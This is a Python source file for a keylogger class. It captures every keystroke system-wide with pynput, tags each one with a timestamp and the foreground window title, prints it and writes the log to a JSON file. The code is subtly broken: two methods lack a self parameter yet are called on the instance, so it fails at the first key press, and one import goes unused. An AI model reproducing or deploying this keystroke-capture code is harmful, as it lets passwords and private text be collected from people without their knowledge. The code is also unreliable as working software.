import json
import threading
import os
import platform
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from pynput import keyboard
from logger import get_active_window_title

class WindowKeyLogger:
    def __init__(self, output_path: Path, stop_key: keyboard.Key = keyboard.Key.esc) -> None:
        self.output_path = output_path
        self.stop_key = stop_key
        self._stop_event = threading.Event()
        self._lock = threading.Lock()
        self._events: list[dict[str, Any]] = []

    def _on_press(self, key: keyboard.Key | keyboard.KeyCode) -> bool | None:
        if key == self.stop_key:
            print("\n[info] Stop hotkey pressed. Shutting down...")
            self.stop()
            return False

        record = {
            "timestamp": datetime.now(timezone.utc).isoformat(),
            "window": self.get_active_window_title(),
            "key": self.format_key(key),
        }

        with self._lock:
            self._events.append(record)

        print(f"[{record['timestamp']}] ({record['window']}) -> {record['key']}")
        return None
    
    def format_key(key: keyboard.Key | keyboard.KeyCode) -> str:
        """Normalize pynput key objects into readable strings."""
        try:
            if isinstance(key, keyboard.KeyCode) and key.char is not None:
                return key.char
            return str(key)
        except Exception:
            return repr(key)
    

    def save(self) -> None:
            """Persist captured events to JSON."""
            with self._lock:
                payload = {
                    "saved_at": datetime.now(timezone.utc).isoformat(),
                    "count": len(self._events),
                    "events": list(self._events),
                }

            self.output_path.parent.mkdir(parents=True, exist_ok=True)
            tmp_path = self.output_path.with_suffix(".json.tmp")
            with tmp_path.open("w", encoding="utf-8") as f:
                json.dump(payload, f, indent=2, ensure_ascii=False)
            tmp_path.replace(self.output_path)
            print(f"[info] Saved {payload['count']} events to {self.output_path}")

    def stop(self) -> None:
        self._stop_event.set()

    def get_active_window_title() -> str:
        """Return the active window title on Windows, with a safe cross-platform fallback."""
        system = platform.system()
        if system == "Windows":
            import ctypes

            user32 = ctypes.windll.user32
            hwnd = user32.GetForegroundWindow()
            if not hwnd:
                return "Unknown"
            length = user32.GetWindowTextLengthW(hwnd)
            if length == 0:
                return "Unknown"
            buf = ctypes.create_unicode_buffer(length + 1)
            user32.GetWindowTextW(hwnd, buf, length + 1)
            return buf.value or "Unknown"

        # Best-effort fallback for Linux/macOS without extra OS-specific dependencies
        return os.environ.get("WINDOWTITLE") or f"{system} (window lookup unsupported)"

    def run(self) -> None:
        print(f"[info] Logging started. Press {self.stop_key} or Ctrl+C to stop.")
        listener = keyboard.Listener(on_press=self._on_press)
        listener.start()
        try:
            while not self._stop_event.is_set():
                self._stop_event.wait(timeout=0.25)
        except KeyboardInterrupt:
            print("\n[info] Ctrl+C received. Shutting down...")
            self.stop()
        finally:
            listener.stop()
            listener.join(timeout=2.0)
            self.save()

